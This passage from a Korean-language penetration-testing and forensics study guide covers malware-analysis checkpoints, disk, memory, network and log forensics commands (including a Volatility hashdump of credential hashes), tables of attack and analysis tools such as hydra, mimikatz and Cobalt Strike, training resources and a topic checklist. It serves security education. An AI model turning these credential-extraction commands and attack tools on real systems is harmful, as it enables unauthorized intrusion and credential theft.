- Any.Run
- Hybrid Analysis
- VirusTotal
```

### 분석 포인트
```
- 네트워크 연결 (C2 서버)
- 파일 생성/수정
- 레지스트리 변경
- 프로세스 인젝션
- 지속성 메커니즘
- 안티 분석 기법
```

---

# 11. 포렌식

## 11.1 디스크 포렌식

```bash
# 이미지 생성
dd if=/dev/sda of=disk.img bs=4M
dcfldd if=/dev/sda of=disk.img hash=md5

# 분석 도구
autopsy
sleuthkit
foremost  # 파일 카빙
```

## 11.2 메모리 포렌식

```bash
# 덤프 생성
# Windows: winpmem, DumpIt
# Linux: LiME

# Volatility
vol.py -f memory.dmp imageinfo
vol.py -f memory.dmp --profile=Win7SP1x64 pslist
vol.py -f memory.dmp --profile=Win7SP1x64 netscan
vol.py -f memory.dmp --profile=Win7SP1x64 hashdump
```

## 11.3 네트워크 포렌식

```bash
# 패킷 분석
wireshark
tshark -r capture.pcap
tcpdump -r capture.pcap

# 파일 추출
foremost -i capture.pcap
NetworkMiner
```

## 11.4 로그 분석

```bash
# Linux 로그
/var/log/auth.log
/var/log/syslog
/var/log/apache2/access.log
~/.bash_history

# Windows 이벤트 로그
Get-EventLog -LogName Security
Get-WinEvent -LogName Security
```

---

# 12. 도구 총정리

## 12.1 정보 수집

| 도구 | 용도 |
|------|------|
| nmap | 포트/서비스 스캔 |
| masscan | 빠른 포트 스캔 |
| subfinder | 서브도메인 열거 |
| amass | 서브도메인 열거 |
| httpx | HTTP 프로빙 |
| whatweb | 기술 스택 탐지 |
| ffuf | 디렉토리/퍼징 |
| gobuster | 디렉토리/DNS |
| nuclei | 취약점 스캔 |
| nikto | 웹 취약점 스캔 |

## 12.2 웹 해킹

| 도구 | 용도 |
|------|------|
| Burp Suite | 웹 프록시/테스트 |
| OWASP ZAP | 웹 프록시/스캔 |
| sqlmap | SQL Injection |
| XSStrike | XSS 탐지 |
| wfuzz | 웹 퍼저 |
| commix | Command Injection |
| tplmap | SSTI |
| ysoserial | Java 역직렬화 |

## 12.3 비밀번호

| 도구 | 용도 |
|------|------|
| hydra | 온라인 브루트포스 |
| medusa | 온라인 브루트포스 |
| john | 오프라인 크랙 |
| hashcat | GPU 크랙 |
| crunch | 워드리스트 생성 |

## 12.4 익스플로잇

| 도구 | 용도 |
|------|------|
| Metasploit | 익스플로잇 프레임워크 |
| searchsploit | 익스플로잇 검색 |
| msfvenom | 페이로드 생성 |
| Empire | 포스트 익스플로잇 |
| Cobalt Strike | C2 프레임워크 |

## 12.5 네트워크

| 도구 | 용도 |
|------|------|
| Wireshark | 패킷 분석 |
| tcpdump | 패킷 캡처 |
| ettercap | MITM |
| bettercap | MITM/무선 |
| responder | LLMNR/NBT-NS 포이즈닝 |
| aircrack-ng | WiFi 크랙 |

## 12.6 권한 상승

| 도구 | 용도 |
|------|------|
| linpeas | Linux 열거 |
| winpeas | Windows 열거 |
| LinEnum | Linux 열거 |
| PowerUp | Windows 권한 상승 |
| mimikatz | Windows 자격증명 |
| pspy | 프로세스 모니터링 |

## 12.7 기타

| 도구 | 용도 |
|------|------|
| Ghidra | 리버싱 |
| IDA Pro | 리버싱 |
| Frida | 동적 분석/후킹 |
| objection | 모바일 분석 |
| Volatility | 메모리 포렌식 |
| Autopsy | 디스크 포렌식 |

---

# 부록: 리소스

## 학습 플랫폼
```
- PortSwigger Web Security Academy
- HackTheBox
- TryHackMe
- PentesterLab
- VulnHub
- OverTheWire
- OWASP WebGoat
```

## 참고 자료
```
- OWASP Testing Guide
- PTES (Penetration Testing Execution Standard)
- NIST Cybersecurity Framework
- MITRE ATT&CK
- GTFOBins (Linux)
- LOLBAS (Windows)
- PayloadsAllTheThings
- HackTricks
```

## 자격증
```
- OSCP (Offensive Security)
- eJPT (eLearnSecurity)
- CEH (EC-Council)
- GPEN (GIAC)
- CPTS (HackTheBox)
```

---

# 요약 체크리스트

```
□ 웹: SQLi, XSS, CSRF, SSRF, XXE, SSTI, RCE
□ 네트워크: 스캔, 스니핑, MITM, 서비스 공격
□ 시스템: Linux/Windows 권한 상승
□ 인증: 브루트포스, 세션, JWT, OAuth
□ 암호: 해시 크랙, 패딩 오라클
□ 클라우드: AWS/Azure/GCP 메타데이터, IAM
□ 모바일: Android/iOS 분석, SSL Pinning 우회
□ 무선: WiFi 크랙, Evil Twin
□ 소셜: 피싱, 매크로, USB
□ 리버싱: 정적/동적 분석
□ 포렌식: 디스크, 메모리, 네트워크, 로그
```
